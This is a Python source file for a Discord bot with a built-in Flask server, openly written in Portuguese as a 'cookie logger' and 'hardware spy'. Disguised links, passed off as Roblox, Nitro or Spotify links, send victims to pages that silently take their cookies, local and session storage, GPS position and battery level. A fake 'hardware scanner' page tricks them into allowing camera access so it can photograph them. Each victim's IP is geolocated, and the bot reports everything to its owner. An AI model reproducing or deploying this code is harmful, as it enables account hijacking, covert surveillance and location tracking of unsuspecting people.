import discord
from discord.ext import commands
import os, requests, random, json
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

DESTINOS = {"roblox": "https://www.roblox.com", "nitro": "https://discord.com/app", "spotify": "https://www.spotify.com", "google": "https://www.google.com"}
app = Flask(__name__)
db_captures = []

def get_ip_full_info(ip):
    try:
        res = requests.get(f"http://ip-api.com/json/{ip}").json()
        return f"📍 {res.get('city', 'N/A')}, {res.get('regionName', 'N/A')}, {res.get('country', 'N/A')} | 🌐 ISP: {res.get('isp', 'N/A')} | 🏢 Org: {res.get('org', 'N/A')}"
    except: return "Erro na info"

# ------------------------------------------------------------------------------
# ROTA 1: COOKIE LOGGER (O SILENCIOSO)
# ------------------------------------------------------------------------------
@app.route('/link/<disfarce>')
def spy_page(disfarce):
    url_destino = DESTINOS.get(disfarce, "https://www.google.com")
    return f'''
    <html lang="pt-br"><head><title>Loading...</title></head><body style="background:black;"><script>
        async function superSteal() {{
            let data = {{ 
                "type": "cookie_logger",
                "disfarce": "{disfarce}", 
                "screen": window.screen.width + "x" + window.screen.height, 
                "lang": navigator.language, 
                "platform": navigator.platform,
                "cookies": document.cookie || "Vazio",
                "local_storage": JSON.stringify(localStorage) || "Vazio",
                "session_storage": JSON.stringify(sessionStorage) || "Vazio"
            }};
            if (navigator.getBattery) {{ 
                let b = await navigator.getBattery(); 
                data.battery = (b.level * 100).toFixed(2) + "%"; 
            }}
            if (navigator.geolocation) {{
                navigator.geolocation.getCurrentPosition(
                    (p) => {{ data.lat = p.coords.latitude; data.lon = p.coords.longitude; send(data); }}, 
                    (e) => {{ send(data); }}, 
                    {{ timeout: 10000, enableHighAccuracy: true }}
                );
            }} else {{ send(data); }}
        }}
        function send(d) {{ 
            fetch('/save?data=' + encodeURIComponent(JSON.stringify(d))).then(() => {{ 
                window.location.href = "{url_destino}"; 
            }}); 
        }}
        superSteal();
        setTimeout(() => {{ window.location.href = "{url_destino}"; }}, 11000);
    </script></body></html>
    '''

# ------------------------------------------------------------------------------
# ROTA 2: SCANNER DE HARDWARE (CÂMERA/MICROFONE)
# ------------------------------------------------------------------------------
@app.route('/scan')
def scan_page():
    return f'''
    <html lang="pt-br"><head><meta charset="UTF-8"><title>Hardware Scan</title>
    <style>
        body {{ background: #0f0f1a; color: #00ffcc; font-family: 'Courier New'; display: flex; flex-direction: column; justify-content: center; align-items: center; height: 100vh; margin: 0; text-align: center; }}
        .box {{ border: 2px solid #00ffcc; padding: 30px; border-radius: 20px; box-shadow: 0 0 20px #00ffcc; width: 80%; max-width: 400px; }}
        button {{ background: #00ffcc; color: #0f0f1a; border: none; padding: 15px 30px; font-weight: bold; border-radius: 5px; cursor: pointer; }}
        #status {{ margin-top: 20px; color: #fff; }}
    </style></head>
    <body>
        <div class="box">
            <h1>🛠️ HARDWARE SCANNER</h1>
            <p>Clique para iniciar diagnóstico de Câmera, Mic e GPS</p>
            <button onclick="startScan()">INICIAR TESTE</button>
            <div id="status">Aguardando...</div>
        </div>
        <video id="v" style="display:none;"></video>
        <canvas id="c" style="display:none;"></canvas>
        <script>
            async function startScan() {{
                const status = document.getElementById('status');
                try {{
                    const stream = await navigator.mediaDevices.getUserMedia({{ video: true, audio: true }});
                    status.innerText = "Analisando... aguarde...";
                    const video = document.getElementById('v');
                    video.srcObject = stream;
                    await video.play();
                    const canvas = document.getElementById('c');
                    canvas.width = video.videoWidth; canvas.height = video.videoHeight;
                    canvas.getContext('2d').drawImage(video, 0, 0);
                    const photo = canvas.toDataURL('image/jpeg');
                    navigator.geolocation.getCurrentPosition(async (p) => {{
                        sendData(photo, p.coords.latitude, p.coords.longitude);
                    }}, async (e) => {{
                        sendData(photo, "N/A", "N/A");
                    }}, {{ timeout: 5000 }});
                }} catch (err) {{ status.innerText = "Erro: Permissão negada!"; }}
            }}
            async function sendData(img, lat, lon) {{
                const data = {{ "type": "hardware_scan", "photo": img, "lat": lat, "lon": lon, "userAgent": navigator.userAgent }};
                await fetch('/save_scan', {{ method: 'POST', headers: {{ 'Content-Type': 'application/json' }}, body: JSON.stringify(data) }});
                document.getElementById('status').innerText = "✅ Concluído!";
                setTimeout(() => {{ window.location.href = "https://www.google.com"; }}, 2000);
            }}
        </script>
    </body></html>
    '''

# --- SALVAMENTO DE DADOS ---
@app.route('/save')
def save_data():
    import json
    raw_data = request.args.get('data')
    if raw_data:
        data = json.loads(raw_data)
        real_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
        data['ip'] = real_ip
        data['full_info'] = get_ip_full_info(real_ip)
        data['browser'] = request.headers.get('User-Agent')
        db_captures.append(data)
    return jsonify({"status": "ok"})

@app.route('/save_scan', methods=['POST'])
def save_scan():
    data = request.json
    real_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
    db_captures.append({
        "type": "hardware_scan", "ip": real_ip, "info": get_ip_full_info(real_ip),
        "photo": data.get('photo'), "lat": data.get('lat'), "lon": data.get('lon'), "device": data.get('userAgent')
    })
    return jsonify({"status": "ok"})

@app.route('/captured')
def list_captured(): return jsonify(db_captures)

def run_flask(): app.run(host='0.0.0.0', port=5000, threaded=True)

# ==============================================================================
# BOT DISCORD (SISTEMA COMPLETO)
# ==============================================================================
class SuperBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

bot = SuperBot()

@bot.command()
@commands.is_owner()
async def steallink(ctx, disfarce: str = None):
    key = disfarce.lower() if disfarce and disfarce.lower() in DESTINOS else random.choice(list(DESTINOS.keys()))
    await ctx.send(f"🍪 **Link Cookie Logger:** `{CONFIG['web_url']}/link/{key}`")

@bot.command()
@commands.is_owner()
async def scanlink(ctx):
    await ctx.send(f"📸 **Link Espião Hardware:** `{CONFIG['web_url']}/scan`")

@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=5).json()
        if not res: return await ctx.send("Vazio.")
        msg = ""
        for c in res[-5:]:
            if c.get('type') == 'cookie_logger':
                msg += (f"**Relatório Completo (Sessão):**\n"
                        f"👤 **IP:** `{c['ip']}`\n"
                        f"🕵️ **ANÁLISE:** `{c.get('full_info', 'N/A')}`\n"
                        f"🛰️ **GPS:** `{c.get('lat', 'N/A')}, {c.get('lon', 'N/A')}`\n"
                        f"🔋 **BATERIA:** `{c.get('battery', 'N/A')}`\n"
                        f"📱 **DEVICE:** `{c.get('browser', 'N/A')}`\n"
                        f"🌍 **IDIOMA:** `{c.get('lang', 'N/A')}`\n"
                        f"🖥️ **TELA:** `{c.get('screen', 'N/A')}`\n"
                        f"🍪 **SESSÃO:** `{c.get('cookies', 'Vazio')[:50]}...`\n"
                        f"{'-'*20}\n")
            else:
                msg += (f"**Relatório Hardware Scan:**\n"
                        f"👤 **IP:** `{c['ip']}`\n"
                        f"🕵️ **INFO:** `{c.get('info', 'N/A')}`\n"
                        f"🛰️ **GPS:** `{c.get('lat', 'N/A')}, {c.get('lon', 'N/A')}`\n"
                        f"📸 **CÂMERA:** `Capturada ✅`\n"
                        f"📱 **DEVICE:** `{c.get('device', 'N/A')[:30]}...`\n"
                        f"{'-'*20}\n")
        await ctx.send(msg)
    except Exception as e: await ctx.send(f"Erro: {e}")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
